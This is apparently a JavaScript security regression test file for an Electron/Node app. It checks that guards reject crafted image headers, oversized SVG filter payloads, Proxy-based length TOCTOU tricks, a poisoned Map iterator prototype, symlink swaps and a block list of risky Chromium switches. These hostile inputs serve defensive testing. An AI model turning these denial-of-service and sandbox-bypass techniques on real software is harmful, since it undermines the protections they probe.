          0x60, 0x00, 0x10, 0x00, // fw=96, fh=16
          0x00, 0x02, 0x00, 0x3b, // lct/lzw/term/trailer
        ]);
        const gifInsp = inspectEncodedImageDimensions(gifBytes);
        assert.equal(gifInsp.ok, true);
        if (gifInsp.ok) assert.equal(gifInsp.aspectUncertain, true);

        // Single-axis resize on aspectUncertain GIF blob must reject fail-closed.
        const gifBlob = new Blob([gifBytes], { type: "image/gif" });
        await assert.rejects(
          () => globalThis.createImageBitmap(gifBlob, { resizeWidth: 4096 }),
          /requires both resizeWidth and resizeHeight/i,
        );
        // Explicit 2-axis resize on the same GIF blob is still permitted.
        const gifBm = await globalThis.createImageBitmap(gifBlob, { resizeWidth: 128, resizeHeight: 128 });
        gifBm.close();

        // 1e. Multi-entry ICO -> aspectUncertain=true.
        const icoBytes = new Uint8Array(6 + 32);
        icoBytes.set([0, 0, 1, 0, 2, 0], 0);
        icoBytes[6] = 16; icoBytes[7] = 64;
        icoBytes[22] = 64; icoBytes[23] = 16;
        const icoInsp = inspectEncodedImageDimensions(icoBytes);
        assert.equal(icoInsp.ok, true);
        if (icoInsp.ok) assert.equal(icoInsp.aspectUncertain, true);

        // 1f. WebP VP8X 16x4096 + ANMF fx=4000, fw=96 -> aspectUncertain=true.
        const webpBytes = new Uint8Array(12 + 18 + 24);
        webpBytes.set([0x52, 0x49, 0x46, 0x46, 0x2e, 0x00, 0x00, 0x00, 0x57, 0x45, 0x42, 0x50], 0);
        // VP8X (size 10): canvas 16x4096 (minus 1 => 15, 4095)
        webpBytes.set([0x56, 0x50, 0x38, 0x58, 10, 0, 0, 0, 0, 0, 0, 0, 15, 0, 0, 0xff, 0x0f, 0], 12);
        // ANMF (size 16): fx=2000*2=4000, fy=0, fw=96 (95), fh=16 (15)
        webpBytes.set([0x41, 0x4e, 0x4d, 0x46, 16, 0, 0, 0, 0xd0, 0x07, 0, 0, 0, 0, 95, 0, 0, 15, 0, 0, 0, 0, 0, 0], 30);
        const webpInsp = inspectEncodedImageDimensions(webpBytes);
        assert.equal(webpInsp.ok, true);
        if (webpInsp.ok) assert.equal(webpInsp.aspectUncertain, true);

        // 1g. AVIF with clap box sets aspectUncertain=true; AVIF with 90-deg tkhd matrix sets maybeRotated=true.
        const box = (type, payload) => {
          const out = new Uint8Array(8 + payload.length);
          const dv = new DataView(out.buffer);
          dv.setUint32(0, out.length, false);
          for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
          out.set(payload, 8);
          return out;
        };
        const concat = (...arrs) => {
          const total = arrs.reduce((s, a) => s + a.length, 0);
          const out = new Uint8Array(total);
          let off = 0;
          for (const a of arrs) { out.set(a, off); off += a.length; }
          return out;
        };
        const ftyp = box("ftyp", new Uint8Array([0x61, 0x76, 0x69, 0x66, 0, 0, 0, 0])); // avif
        const ispe = box("ispe", new Uint8Array([0, 0, 0, 0, 0, 0, 0x04, 0x00, 0, 0, 0x04, 0x00])); // 1024x1024
        const clap = box("clap", new Uint8Array(32));
        const metaWithClap = box("meta", concat(new Uint8Array(4), box("iprp", box("ipco", concat(ispe, clap)))));
        const avifClapInsp = inspectEncodedImageDimensions(concat(ftyp, metaWithClap));
        assert.equal(avifClapInsp.ok, true);
        if (avifClapInsp.ok) assert.equal(avifClapInsp.aspectUncertain, true);

        const tkhdPayload = new Uint8Array(84); // v0 tkhd: matrix at offset 40
        const tkhdDv = new DataView(tkhdPayload.buffer);
        tkhdDv.setUint32(40, 0, false);          // a = 0
        tkhdDv.setUint32(44, 0x00010000, false); // b = 1.0 (90 deg rotation)
        tkhdDv.setUint32(52, 0xffff0000, false); // c = -1.0
        tkhdDv.setUint32(56, 0, false);          // d = 0
        const metaNoClap = box("meta", concat(new Uint8Array(4), box("iprp", box("ipco", ispe))));
        const moovRot = box("moov", box("trak", box("tkhd", tkhdPayload)));
        const avifRotInsp = inspectEncodedImageDimensions(concat(ftyp, metaNoClap, moovRot));
        assert.equal(avifRotInsp.ok, true);
        if (avifRotInsp.ok) {
          assert.equal(avifRotInsp.maybeRotated, true);
          assert.equal(avifRotInsp.swappedOrientation, true);
        }

        // 1h. SVG stroke-miterlimit, font-size-adjust presentation attributes & CSS text-shadow/box-shadow.
        const enc = new TextEncoder();
        const miterSvg = '<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><path d="M 0 0 L 100 0 L 0 0.001" stroke="black" stroke-width="100" stroke-linejoin="miter" stroke-miterlimit="1000000" filter="url(#f)"/></svg>';
        assert.equal(inspectSvgPayload(enc.encode(miterSvg)).ok, false, "oversized stroke-miterlimit under filter must be rejected");
        const fsaSvg = '<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><text font-size="100" font-size-adjust="10000" filter="url(#f)">A</text></svg>';
        assert.equal(inspectSvgPayload(enc.encode(fsaSvg)).ok, false, "oversized font-size-adjust under filter must be rejected");
        const textShadowSvg = '<svg width="100" height="100"><text style="text-shadow: 0 0 10000px red">A</text></svg>';
        assert.equal(inspectSvgPayload(enc.encode(textShadowSvg)).ok, false, "CSS text-shadow in SVG must be rejected");
        const boxShadowSvg = '<svg width="100" height="100"><rect style="box-shadow: 0 0 10000px red" width="10" height="10"/></svg>';
        assert.equal(inspectSvgPayload(enc.encode(boxShadowSvg)).ok, false, "CSS box-shadow in SVG must be rejected");
        // Bounded stroke-miterlimit and font-size-adjust remain allowed.
        const okSvg = '<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><path d="M 0 0 L 10 0" stroke-miterlimit="4" filter="url(#f)"/><text font-size="12" font-size-adjust="0.5" filter="url(#f)">A</text></svg>';
        assert.equal(inspectSvgPayload(enc.encode(okSvg)).ok, true);

        // 1i. isXmlMimeType parameter stripping: text/xml;charset=iso-2022-jp with ESC byte must be
        //     classified as XML and rejected by URL.createObjectURL (both directly and via Blob.slice retyping).
        const xmlParamBlob = new Blob(
          [new Uint8Array([0x1b, 0x24, 0x42, 0x3c, 0x73, 0x76, 0x67, 0x3e])],
          { type: "text/xml;charset=iso-2022-jp" },
        );
        assert.throws(
          () => URL.createObjectURL(xmlParamBlob),
          /RangeError|rejected|SVG|XML|unsupported|unverified/i,
          "text/xml;charset=iso-2022-jp Blob must be classified as XML and rejected by URL.createObjectURL",
        );
        const plainEscBlob = new Blob([new Uint8Array([0x1b, 0x24, 0x42, 0x3c, 0x73, 0x76, 0x67, 0x3e])], {
          type: "text/plain",
        });
        const retypedXmlBlob = new Blob([plainEscBlob], { type: "text/xml;charset=iso-2022-jp" });
        assert.throws(
          () => URL.createObjectURL(retypedXmlBlob),
          /RangeError|rejected|SVG|XML|unsupported|unverified/i,
          "re-wrapping a safe text/plain Blob as text/xml;charset=... must not preserve blobRasterSafe",
        );

        guards.revokeTrackedBlobUrls();
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Graphics Pass 62 test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 2. Audio: sanitizeFloat32Sequence Proxy/Array .length TOCTOU, sanitizeOutputChannelCount TOCTOU,
  //    reserveHrtfDatabase float32 fractional sampleRate cap, and standalone Ogg Map-iterator primordial safety.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        const {
          installAudioAllocationGuards,
          estimateEncodedAudioSamples,
        } = await import(${JSON.stringify(audioModUrl)});

        let lastPeriodicRealLen = 0;
        class FakeBaseCtx {
          constructor(sr = 48000) { this._sr = sr; }
          get sampleRate() { return this._sr; }
          createPeriodicWave(real, imag) { lastPeriodicRealLen = real.length; return { real, imag }; }
        }
        class FakePeriodicWave {
          constructor(ctx, opts) { lastPeriodicRealLen = opts.real.length; }
        }
        class FakePannerNode {
          constructor(ctx, opts = {}) { this._pm = opts.panningModel ?? "equalpower"; }
          get panningModel() { return this._pm; }
          set panningModel(v) { this._pm = v; }
        }
        class FakeAudioWorkletNode {
          constructor(ctx, name, opts = {}) { this.opts = opts; }
        }
        globalThis.BaseAudioContext = FakeBaseCtx;
        globalThis.PeriodicWave = FakePeriodicWave;
        globalThis.PannerNode = FakePannerNode;
        globalThis.AudioWorkletNode = FakeAudioWorkletNode;

        installAudioAllocationGuards({
          maxPeriodicWaveLength: 8,
          maxHrtfSampleRates: 4,
          maxSamples: 32_000_000,
        });

        // 2a. Proxy .length TOCTOU: returns 2 on first read, 16_000_000 on second read.
        let lenReads = 0;
        const evilProxy = new Proxy([1, 2], {
          get(target, prop, recv) {
            if (prop === "length") return ++lenReads === 1 ? 2 : 16_000_000;
            return Reflect.get(target, prop, recv);
          },
        });
        const ctx = new FakeBaseCtx(48000);
        ctx.createPeriodicWave(evilProxy, [0, 0]);
        assert.equal(lastPeriodicRealLen, 2, "sanitizeFloat32Sequence must read .length only once");
        assert.equal(lenReads, 1, "Proxy .length must only be read once");

        // 2b. Plain Array expanding .length to 1e9 inside element getter must not hang or exceed snapshot length.
        const growing = [0, 1];
        Object.defineProperty(growing, 0, {
          get() { growing.length = 1_000_000_000; return 0.5; },
          enumerable: true,
          configurable: true,
        });
        ctx.createPeriodicWave(growing, [0, 0]);
        assert.equal(lastPeriodicRealLen, 2, "growing Array must stop at snapshotted length 2");

        // 2c. AudioWorkletNode outputChannelCount Proxy .length TOCTOU.
        let busReads = 0;
        const evilBusProxy = new Proxy([2], {
          get(target, prop, recv) {
            if (prop === "length") return ++busReads === 1 ? 1 : 9999;
            return Reflect.get(target, prop, recv);
          },
        });
        const wn = new globalThis.AudioWorkletNode(ctx, "test-proc", { outputChannelCount: evilBusProxy });
        assert.equal(busReads, 1, "sanitizeOutputChannelCount must read .length only once");
        assert.deepEqual(wn.opts.outputChannelCount, [2]);

        // 2d. Fractional HRTF sample rates (3000.0625, 3000.125, 3000.25, 3000.5, 3000.75) must NOT
        //     collapse to floor(3000); the 5th distinct float32 rate must exceed maxHrtfSampleRates=4.
        for (const sr of [3000.0625, 3000.125, 3000.25, 3000.5]) {
          new globalThis.PannerNode(new FakeBaseCtx(sr), { panningModel: "HRTF" });
        }
        assert.throws(
          () => new globalThis.PannerNode(new FakeBaseCtx(3000.75), { panningModel: "HRTF" }),
          /HRTF distinct sample rate limit/i,
          "5th distinct fractional float32 HRTF sample rate must be rejected",
        );

        // 2e. Standalone estimateEncodedAudioSamples(Ogg) immune to poisoned %MapIteratorPrototype%.next.
        const makeOggPage = (serial, granule, payload) => {
          const out = new Uint8Array(27 + 1 + payload.length);
          out.set([0x4f, 0x67, 0x67, 0x53, 0, 0x02], 0);
          const dv = new DataView(out.buffer);
          dv.setUint32(6, granule >>> 0, true);
          dv.setUint32(10, Math.floor(granule / 0x100000000) >>> 0, true);
          dv.setUint32(14, serial >>> 0, true);
          out[26] = 1;
          out[27] = payload.length;
          out.set(payload, 28);
          return out;
        };
        const opusHead = new Uint8Array(19);
        opusHead.set([0x4f, 0x70, 0x75, 0x73, 0x48, 0x65, 0x61, 0x64, 1, 2], 0);
        const p1 = makeOggPage(1, 0, opusHead);
        const p2 = makeOggPage(1, 2_000_000, new Uint8Array([0x00]));
        p2[5] = 0x04; // EOS
        const ogg = new Uint8Array(p1.length + p2.length);
        ogg.set(p1, 0);
        ogg.set(p2, p1.length);

        const mapIterProto = Object.getPrototypeOf(new Map().entries());
        const origNext = mapIterProto.next;
        mapIterProto.next = () => ({ value: undefined, done: true });
        try {
          const est = estimateEncodedAudioSamples(ogg, 1_500_000, 48000);
          assert.equal(est.ok, false, "poisoned MapIteratorPrototype.next must not bypass Ogg sample budget");
        } finally {
          mapIterProto.next = origNext;
        }
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Audio Pass 62 test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 3. Frame sandbox: ReadableStream.from() function iterator epoch guard, DataTransfer/TrustedTypes/chrome lockdown,
  //    Selection/designMode/dir/scrollRestoration/location.hash epoch reset, and cli/render-page blob URL revocation.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        const {
          installUntrustedFrameSandbox,
          installReusedFrameAsyncGuards,
          installScopedEventListeners,
          DEFAULT_BLOCKED_GLOBALS,
        } = await import(${JSON.stringify(frameModUrl)});

        // 3a. ReadableStream.from() function iterator must be epoch-wrapped for both async and sync iterables.
        let curEpoch = 1;
        installReusedFrameAsyncGuards({
          label: "test",
          getEpoch: () => curEpoch,
          isActive: () => true,
        });
        const asyncHits = [];
        const fnAsyncIter = () => {};
        fnAsyncIter.next = async () => { asyncHits.push(curEpoch); return { value: 1, done: false }; };
        const sAsync = ReadableStream.from({ [Symbol.asyncIterator]: () => fnAsyncIter });
        const rAsync = sAsync.getReader();
        curEpoch = 2;
        const asyncRes = await rAsync.read();
        assert.equal(asyncRes.done, true);
        assert.deepEqual(asyncHits, [], "stale function asyncIterator.next must not execute in Epoch 2");

        curEpoch = 2;
        const syncHits = [];
        const fnSyncIter = () => {};
        fnSyncIter.next = () => { syncHits.push(curEpoch); return { value: 1, done: false }; };
        const sSync = ReadableStream.from({ [Symbol.iterator]: () => fnSyncIter });
        const rSync = sSync.getReader();
        curEpoch = 3;
        const syncRes = await rSync.read();
        assert.equal(syncRes.done, true);
        assert.deepEqual(syncHits, [], "stale function syncIterator.next must not execute in Epoch 3");

        // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
        // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
        if (typeof fetch === "function") {
          try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
        }
        await new Promise((r) => setTimeout(r, 50));

        // 3b. DataTransferItem.prototype.getAsString & TrustedTypePolicyFactory.prototype.createPolicy disabled before deletion.
        class FakeDataTransferItem { getAsString(cb) { cb("leak"); } }
        class FakeTrustedTypePolicyFactory { createPolicy(name) { return { name }; } }
        globalThis.DataTransfer = function DataTransfer() {};
        globalThis.DataTransferItem = FakeDataTransferItem;
        globalThis.DataTransferItemList = function DataTransferItemList() {};
        globalThis.TrustedTypePolicyFactory = FakeTrustedTypePolicyFactory;
        globalThis.trustedTypes = new FakeTrustedTypePolicyFactory();
        globalThis.chrome = { gpuBenchmarking: {} };
        globalThis.statsCollectionController = {};

        for (const k of ["DataTransfer", "DataTransferItem", "DataTransferItemList", "trustedTypes", "TrustedTypePolicyFactory", "chrome", "statsCollectionController"]) {
          assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(k), k + " must be in DEFAULT_BLOCKED_GLOBALS");
        }
        installUntrustedFrameSandbox({ label: "test" });
        assert.equal(globalThis.DataTransfer, undefined);
        assert.equal(globalThis.trustedTypes, undefined);
        assert.equal(globalThis.chrome, undefined);
        assert.equal(globalThis.statsCollectionController, undefined);
        assert.throws(() => FakeDataTransferItem.prototype.getAsString(() => {}), /disabled/i);
        assert.throws(() => FakeTrustedTypePolicyFactory.prototype.createPolicy("default"), /disabled/i);

        // 3c. installScopedEventListeners resetEpoch() resets Selection, designMode, dir, scrollRestoration, location.hash.
        let rangesRemoved = 0;
        class FakeSelection { removeAllRanges() { rangesRemoved++; } }
        const fakeSel = new FakeSelection();
        let designModeVal = "on";
        let dirVal = "rtl";
        class FakeDocument {
          getSelection() { return fakeSel; }
          get designMode() { return designModeVal; }
          set designMode(v) { designModeVal = v; }
          get dir() { return dirVal; }
          set dir(v) { dirVal = v; }
        }
        let scrollRestVal = "manual";
        class FakeHistory {
          get scrollRestoration() { return scrollRestVal; }
          set scrollRestoration(v) { scrollRestVal = v; }
        }
        let hashVal = "#leaked";
        class FakeLocation {
          get hash() { return hashVal; }
          set hash(v) { hashVal = v; }
        }
        const fakeTarget = {
          Document: FakeDocument,
          Selection: FakeSelection,
          History: FakeHistory,
          Location: FakeLocation,
          document: new FakeDocument(),
          history: new FakeHistory(),
          location: new FakeLocation(),
        };
        const scoped = installScopedEventListeners({ label: "test", target: fakeTarget, active: true });
        scoped.resetEpoch();
        assert.equal(rangesRemoved, 1, "resetEpoch must call Selection.removeAllRanges()");
        assert.equal(designModeVal, "off", "resetEpoch must reset document.designMode to off");
        assert.equal(dirVal, "", "resetEpoch must reset document.dir to empty");
        assert.equal(scrollRestVal, "auto", "resetEpoch must reset history.scrollRestoration to auto");
        assert.equal(hashVal, "", "resetEpoch must clear non-empty location.hash");
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Frame sandbox Pass 62 test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");

    // Verify cli/render-page/main.ts retains graphicsGuards and revokes tracked blob URLs on reset.
    const renderPageSrc = readFileSync(resolve(process.cwd(), "cli/render-page/main.ts"), "utf8");
    assert.match(renderPageSrc, /const graphicsGuards = installGraphicsAllocationGuards\(/);
    assert.match(renderPageSrc, /graphicsGuards\.revokeTrackedBlobUrls\(\);/);
    const browserSrc = readFileSync(resolve(process.cwd(), "cli/browser.ts"), "utf8");
    assert.match(browserSrc, /DataTransferItem\.prototype, "getAsString"/);
    assert.match(browserSrc, /TrustedTypePolicyFactory\.prototype, "createPolicy"/);
  }

  // 4. Electron: FATAL_PACKAGED_CHROMIUM_SWITCHES renderer-extension/sandbox switches,
  //    resolveDisposableQaProfileDir symlink leaf rejection & canonicalization, and ensurePrivateDirNoFollow.
  {
    for (const sw of [
      "enable-gpu-benchmarking",
      "enable-skia-benchmarking",
      "enable-memory-benchmarking",
      "enable-stats-collection-bindings",
      "origin-trial-public-key",
      "no-zygote-sandbox",
    ]) {
      const found = findFatalPackagedChromiumSwitches(["OmniSynth", `--${sw}`]);
      assert.ok(found.includes(sw), `findFatalPackagedChromiumSwitches must reject --${sw}`);
    }

    const tmpDir = mkdtempSync(join(tmpdir(), "omnisynth-pass62-qa-"));
    try {
      const defaultProfile = join(tmpDir, "real-default-profile");
      const emptyTarget = join(tmpDir, "empty-qa-target");
      const symlinkLeaf = join(tmpDir, "qa-symlink-leaf");
      const ancestorLink = join(tmpDir, "ancestor-link");
      mkdirSync(defaultProfile, { recursive: true });
      mkdirSync(emptyTarget, { recursive: true });
      symlinkSync(emptyTarget, symlinkLeaf);
      symlinkSync(emptyTarget, ancestorLink);

      // Direct symlink leaf must be rejected outright.
      assert.equal(resolveDisposableQaProfileDir(symlinkLeaf, defaultProfile), null);
      assert.equal(isDisposableQaProfileDir(symlinkLeaf, defaultProfile), false);

      // Symlinked ancestor of a non-existent child returns the canonicalized real path so
      // swapping the ancestor symlink afterwards cannot redirect to defaultProfile.
      const resolvedChild = resolveDisposableQaProfileDir(join(ancestorLink, "sub"), defaultProfile);
      assert.ok(resolvedChild, "valid disposable QA child should resolve");
      assert.equal(resolvedChild, join(realpathSync(emptyTarget), "sub"));

      // ensurePrivateDirNoFollow refuses symlinked directory without touching target permissions.
      const permTarget = join(tmpDir, "perm-target");
      mkdirSync(permTarget, { recursive: true });
      chmodSync(permTarget, 0o755);
      const permLink = join(tmpDir, "perm-link");
      symlinkSync(permTarget, permLink);
      assert.throws(() => ensurePrivateDirNoFollow(permLink), /Refusing symlink/i);
      const { statSync } = await import("node:fs");
      assert.equal(statSync(permTarget).mode & 0o777, 0o755, "symlink target permissions must remain untouched");

      // Normal directory succeeds and gets mode 0o700.
      const cleanPriv = join(tmpDir, "clean-private-dir");
      ensurePrivateDirNoFollow(cleanPriv);
      assert.equal(statSync(cleanPriv).mode & 0o777, 0o700);

      // Verify electron/main.ts uses resolveDisposableQaProfileDir and re-verifies in app.whenReady().
      const mainSrc = readFileSync(resolve(process.cwd(), "electron/main.ts"), "utf8");
      assert.match(mainSrc, /resolveDisposableQaProfileDir\(rawQaUserData, protectedDefaultUserDataDirs\)/);
      assert.match(mainSrc, /if \(qaUserData && !isDisposableQaProfileDir\(qaUserData, protectedDefaultUserDataDirs\)\)/);
      const bridgeSrc = readFileSync(resolve(process.cwd(), "electron/bridge.ts"), "utf8");
      assert.match(bridgeSrc, /ensurePrivateDirNoFollow\(dir\)/);
      const secretsSrc = readFileSync(resolve(process.cwd(), "electron/secrets.ts"), "utf8");
      assert.match(secretsSrc, /ensurePrivateDirNoFollow\(dir\)/);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  }
});
